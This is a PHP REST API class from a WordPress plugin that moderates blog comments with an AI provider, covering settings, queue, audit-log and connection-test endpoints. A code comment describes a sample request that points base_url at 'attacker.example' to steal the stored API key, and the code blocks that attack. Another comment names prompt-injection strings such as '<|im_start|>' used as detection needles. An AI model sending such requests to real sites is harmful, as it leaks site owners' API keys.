<?php
/**
 * REST API
 *
 * Provides REST API endpoints for the React SPA settings page.
 */

namespace Xenon\CommentReviewAgent;

defined('ABSPATH') || exit;

class RestAPI
{
    private static $instance = null;

    public static function get_instance(): self
    {
        if (self::$instance === null) {
            self::$instance = new self();
        }
        return self::$instance;
    }

    private function __construct()
    {
        add_action('rest_api_init', [$this, 'register_routes']);
    }

    /**
     * Check if current user is admin
     */
    public function check_permission(): bool
    {
        return current_user_can('manage_options');
    }

    /**
     * Register REST API routes
     */
    public function register_routes(): void
    {
        $namespace = XCRA_REST_NAMESPACE;

        // Settings
        register_rest_route($namespace, '/settings', [
            [
                'methods' => 'GET',
                'callback' => [$this, 'get_settings'],
                'permission_callback' => [$this, 'check_permission'],
            ],
            [
                'methods' => 'POST',
                'callback' => [$this, 'save_settings'],
                'permission_callback' => [$this, 'check_permission'],
            ],
        ]);

        // Queue
        register_rest_route($namespace, '/queue', [
            'methods' => 'GET',
            'callback' => [$this, 'get_queue'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        register_rest_route($namespace, '/queue/retry/(?P<id>\d+)', [
            'methods' => 'POST',
            'callback' => [$this, 'retry_queue_item'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        register_rest_route($namespace, '/queue/delete/(?P<id>\d+)', [
            'methods' => 'DELETE',
            'callback' => [$this, 'delete_queue_item'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Batch queue operations
        register_rest_route($namespace, '/queue/batch', [
            'methods' => 'POST',
            'callback' => [$this, 'batch_queue_action'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Stats
        register_rest_route($namespace, '/stats', [
            'methods' => 'GET',
            'callback' => [$this, 'get_stats'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Logs
        register_rest_route($namespace, '/logs', [
            'methods' => 'GET',
            'callback' => [$this, 'get_logs'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Clear all logs
        register_rest_route($namespace, '/logs/clear', [
            'methods' => 'DELETE',
            'callback' => [$this, 'clear_logs'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Batch delete logs
        register_rest_route($namespace, '/logs/batch', [
            'methods' => 'DELETE',
            'callback' => [$this, 'batch_delete_logs'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Send the comment behind a log entry back through moderation
        register_rest_route($namespace, '/logs/recheck/(?P<id>\d+)', [
            'methods' => 'POST',
            'callback' => [$this, 'recheck_log_entry'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Test API connection
        register_rest_route($namespace, '/test', [
            'methods' => 'POST',
            'callback' => [$this, 'test_connection'],
            'permission_callback' => [$this, 'check_permission'],
        ]);

        // Manual trigger queue processing
        register_rest_route($namespace, '/process', [
            'methods' => 'POST',
            'callback' => [$this, 'trigger_process'],
            'permission_callback' => [$this, 'check_permission'],
        ]);
    }

    /**
     * GET /settings
     */
    public function get_settings(): \WP_REST_Response
    {
        $settings = get_option('xcra_settings', []);
        
        $defaults = [
            'enabled' => false,
            'ai_provider' => 'openai',
            'ai_model' => 'gpt-4o-mini',
            'api_key' => '',
            'api_base_url' => '',
            'system_prompt' => '',
            'skip_admins' => true,
            'auto_queue_approved' => false,
            'cleanup_days' => 30,
            'cron_interval' => 5,
            'injection_block' => true,
            'injection_patterns' => '',
            'ui_language' => 'en',
            'ui_language_name' => 'English',
        ];

        $merged = wp_parse_args($settings, $defaults);

        // Mask API key
        if (!empty($merged['api_key'])) {
            $merged['api_key_masked'] = substr($merged['api_key'], 0, 8) . '...' . substr($merged['api_key'], -4);
            $merged['api_key_set'] = true;
        } else {
            $merged['api_key_masked'] = '';
            $merged['api_key_set'] = false;
        }
        unset($merged['api_key']);

        return new \WP_REST_Response($merged, 200);
    }

    /**
     * POST /settings
     */
    public function save_settings(\WP_REST_Request $request): \WP_REST_Response
    {
        $params = $request->get_json_params();
        $current = get_option('xcra_settings', []);

        $allowed_keys = [
            'enabled', 'ai_provider', 'ai_model', 'api_key',
            'api_base_url', 'system_prompt', 'skip_admins',
            'auto_queue_approved', 'cleanup_days',
            'cron_interval', 'injection_block', 'injection_patterns',
            'ui_language', 'ui_language_name',
        ];

        foreach ($allowed_keys as $key) {
            if (isset($params[$key])) {
                $current[$key] = $this->sanitize_setting($key, $params[$key]);
            }
        }

        // If api_key is empty string or not provided, keep old key
        if (isset($params['api_key']) && $params['api_key'] === '') {
            // User explicitly cleared the key
            $current['api_key'] = '';
        } elseif (!isset($params['api_key'])) {
            // Key not sent (masked on frontend), keep existing
        }

        update_option('xcra_settings', $current);

        // Update moderation notice transient
        if ($current['enabled'] && get_option('comment_moderation') !== '1') {
            set_transient('xcra_needs_moderation', true, 0);
        } else {
            delete_transient('xcra_needs_moderation');
        }

        // Build frontend-safe settings (mask API key)
        $frontend = $current;
        if (!empty($frontend['api_key'])) {
            $key = $frontend['api_key'];
            $frontend['api_key_masked'] = substr($key, 0, 8) . '...' . substr($key, -4);
            $frontend['api_key_set'] = true;
        } else {
            $frontend['api_key_masked'] = '';
            $frontend['api_key_set'] = false;
        }
        unset($frontend['api_key']);

        return new \WP_REST_Response([
            'success' => true,
            'message' => __('Settings saved', 'xenon-comment-review-agent'),
            'settings' => $frontend,
        ], 200);
    }

    /**
     * Sanitize a setting value
     */
    private function sanitize_setting(string $key, $value)
    {
        switch ($key) {
            case 'enabled':
            case 'skip_admins':
            case 'auto_queue_approved':
            case 'injection_block':
                return (bool) $value;

            case 'injection_patterns':
                // Deliberately NOT sanitize_textarea_field(): it calls wp_strip_all_tags()
                // as soon as the value contains "<", which would silently delete exactly
                // the entries this field exists to hold — a site owner adding
                // "<|im_start|>" or "<system>" as a needle would watch the line vanish on
                // save with no error. These strings are never rendered as HTML; they are
                // compared against comment text with preg_quote(). So only control
                // characters are removed, and line structure is preserved.
                $value = is_string($value) ? $value : '';
                $value = preg_replace('/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/', '', $value);
                return (string) $value;

            case 'cleanup_days':
                return max(1, min(365, absint($value)));

            case 'cron_interval':
                return max(1, min(60, absint($value)));

            case 'api_key':
                return sanitize_text_field($value);

            case 'api_base_url':
                return esc_url_raw($value);

            case 'system_prompt':
                return sanitize_textarea_field($value);

            default:
                return sanitize_text_field($value);
        }
    }

    /**
     * GET /queue
     */
    public function get_queue(\WP_REST_Request $request): \WP_REST_Response
    {
        $queue = ModerationQueue::get_instance();
        $result = $queue->get_items([
            'status' => $request->get_param('status') ?: '',
            'per_page' => $request->get_param('per_page') ?: 20,
            'page' => $request->get_param('page') ?: 1,
        ]);

        return new \WP_REST_Response($result, 200);
    }

    /**
     * POST /queue/retry/{id}
     */
    public function retry_queue_item(\WP_REST_Request $request): \WP_REST_Response
    {
        $id = (int) $request->get_param('id');
        $queue = ModerationQueue::get_instance();
        $success = $queue->retry($id);

        return new \WP_REST_Response([
            'success' => $success,
            'message' => $success ? __('Queued for retry', 'xenon-comment-review-agent') : __('Operation failed', 'xenon-comment-review-agent'),
        ], $success ? 200 : 400);
    }

    /**
     * DELETE /queue/delete/{id}
     */
    public function delete_queue_item(\WP_REST_Request $request): \WP_REST_Response
    {
        $id = (int) $request->get_param('id');
        $queue = ModerationQueue::get_instance();
        $success = $queue->delete($id);

        return new \WP_REST_Response([
            'success' => $success,
        ], $success ? 200 : 400);
    }

    /**
     * POST /queue/batch — Batch queue operations (delete or retry)
     */
    public function batch_queue_action(\WP_REST_Request $request): \WP_REST_Response
    {
        $params = $request->get_json_params();
        $ids = isset($params['ids']) ? array_map('absint', (array) $params['ids']) : [];
        $action = isset($params['action']) ? sanitize_text_field($params['action']) : '';

        if (empty($ids) || !in_array($action, ['delete', 'retry'], true)) {
            return new \WP_REST_Response([
                'success' => false,
                'message' => __('Invalid parameters', 'xenon-comment-review-agent'),
            ], 400);
        }

        $queue = ModerationQueue::get_instance();
        $success_count = 0;

        foreach ($ids as $id) {
            if ($action === 'delete') {
                if ($queue->delete($id)) {
                    $success_count++;
                }
            } elseif ($action === 'retry') {
                if ($queue->retry($id)) {
                    $success_count++;
                }
            }
        }

        return new \WP_REST_Response([
            'success' => $success_count > 0,
            /* translators: %d: number of successfully processed items */
            'message' => sprintf(__('%d records processed', 'xenon-comment-review-agent'), $success_count),
            'count' => $success_count,
        ], 200);
    }

    /**
     * DELETE /logs/batch — Batch delete audit logs
     */
    public function batch_delete_logs(\WP_REST_Request $request): \WP_REST_Response
    {
        $params = $request->get_json_params();
        $ids = isset($params['ids']) ? array_map('absint', (array) $params['ids']) : [];

        if (empty($ids)) {
            return new \WP_REST_Response([
                'success' => false,
                'message' => __('Invalid parameters', 'xenon-comment-review-agent'),
            ], 400);
        }

        $audit_log = AuditLog::get_instance();
        $deleted = $audit_log->delete_by_ids($ids);

        return new \WP_REST_Response([
            'success' => $deleted > 0,
            /* translators: %d: number of deleted log entries */
            'message' => sprintf(__('%d log entries deleted', 'xenon-comment-review-agent'), $deleted),
            'count' => $deleted,
        ], 200);
    }

    /**
     * POST /logs/recheck/{id} — Put a comment through moderation again.
     *
     * The queue's own retry works on a row that is still there; a decided comment no
     * longer has one, so this re-queues it by comment id instead.
     *
     * Responses carry a `code` alongside the message. The admin screen renders in the
     * plugin's own UI language, which is a separate choice from the WordPress locale
     * these strings are translated into, so the client matches on the code and only
     * falls back to the message.
     */
    public function recheck_log_entry(\WP_REST_Request $request): \WP_REST_Response
    {
        $log_id = (int) $request->get_param('id');
        $comment_id = AuditLog::get_instance()->get_comment_id($log_id);

        if (!$comment_id) {
            return new \WP_REST_Response([
                'success' => false,
                'code' => 'not_found',
                'message' => __('Log entry not found', 'xenon-comment-review-agent'),
            ], 404);
        }

        // Same helper the comments-screen row action uses, so a re-review behaves
        // identically wherever it is started from.
        $outcome = CommentHooks::requeue_for_review($comment_id);

        $responses = [
            'queued' => [200, __('Comment queued for another review', 'xenon-comment-review-agent')],
            'gone' => [404, __('That comment no longer exists', 'xenon-comment-review-agent')],
            'spam' => [400, __('This comment is marked as spam. Unmark it in WordPress first.', 'xenon-comment-review-agent')],
            'failed' => [500, __('Operation failed', 'xenon-comment-review-agent')],
        ];
        [$status, $message] = $responses[$outcome] ?? $responses['failed'];

        return new \WP_REST_Response([
            'success' => $outcome === 'queued',
            'code' => $outcome,
            'message' => $message,
        ], $status);
    }

    /**
     * GET /stats
     */
    public function get_stats(): \WP_REST_Response
    {
        $queue = ModerationQueue::get_instance();
        return new \WP_REST_Response($queue->get_stats(), 200);
    }

    /**
     * GET /logs
     */
    public function get_logs(\WP_REST_Request $request): \WP_REST_Response
    {
        $audit_log = AuditLog::get_instance();
        $result = $audit_log->get_logs([
            'action' => $request->get_param('action') ?: '',
            // rest_sanitize_boolean, not a cast: (bool) '0' is false but (bool) 'false'
            // would be true, and the value arrives as a query-string literal.
            'has_injection' => rest_sanitize_boolean($request->get_param('has_injection')),
            'per_page' => $request->get_param('per_page') ?: 20,
            'page' => $request->get_param('page') ?: 1,
        ]);

        return new \WP_REST_Response($result, 200);
    }

    /**
     * POST /test
     */
    public function test_connection(\WP_REST_Request $request): \WP_REST_Response
    {
        $params = $request->get_json_params();
        $settings = get_option('xcra_settings', []);

        $provider_id = sanitize_text_field($params['provider'] ?? 'openai');
        $api_key = sanitize_text_field($params['api_key'] ?? '');
        $base_url = esc_url_raw($params['base_url'] ?? '');

        if (empty($api_key)) {
            // Falling back to the stored key means the request did not prove knowledge of
            // it, so the request is not allowed to choose where it gets sent either:
            // POSTing {api_key:"", base_url:"https://attacker.example"} would otherwise
            // make the site hand the real key to an arbitrary host. Pair the stored key
            // with the stored endpoint. Testing a different endpoint requires typing the
            // key in, which the settings form already does for a newly entered key.
            $api_key = $settings['api_key'] ?? '';
            $base_url = $settings['api_base_url'] ?? '';
        }

        if (empty($api_key)) {
            return new \WP_REST_Response([
                'success' => false,
                'message' => __('Please provide an API key', 'xenon-comment-review-agent'),
            ], 400);
        }

        $provider_manager = AIProviderManager::get_instance();
        $provider = $provider_manager->get_provider($provider_id);

        if (!$provider) {
            return new \WP_REST_Response([
                'success' => false,
                'message' => __('Unknown AI provider', 'xenon-comment-review-agent'),
            ], 400);
        }

        $options = [];
        if (!empty($base_url)) {
            $options['base_url'] = $base_url;
        }

        $result = $provider->validate_api_key($api_key, $options);

        return new \WP_REST_Response([
            'success' => $result['valid'],
            'message' => $result['valid']
                ? __('API connection test succeeded.', 'xenon-comment-review-agent')
                /* translators: %s: error message from API */
                : sprintf(__('Connection failed: %s', 'xenon-comment-review-agent'), $result['error']),
        ], $result['valid'] ? 200 : 400);
    }

    /**
     * POST /process - Manually trigger queue processing
     */
    public function trigger_process(): \WP_REST_Response
    {
        $processor = QueueProcessor::get_instance();
        $processor->process();

        $queue = ModerationQueue::get_instance();
        $stats = $queue->get_stats();

        return new \WP_REST_Response([
            'success' => true,
            'message' => __('Queue processing triggered', 'xenon-comment-review-agent'),
            'stats' => $stats,
        ], 200);
    }

    /**
     * DELETE /logs/clear - Clear all audit logs
     */
    public function clear_logs(): \WP_REST_Response
    {
        $audit_log = AuditLog::get_instance();
        $deleted = $audit_log->clear_all();

        return new \WP_REST_Response([
            'success' => true,
            'deleted' => $deleted,
            'message' => __('Logs cleared', 'xenon-comment-review-agent'),
        ], 200);
    }
}
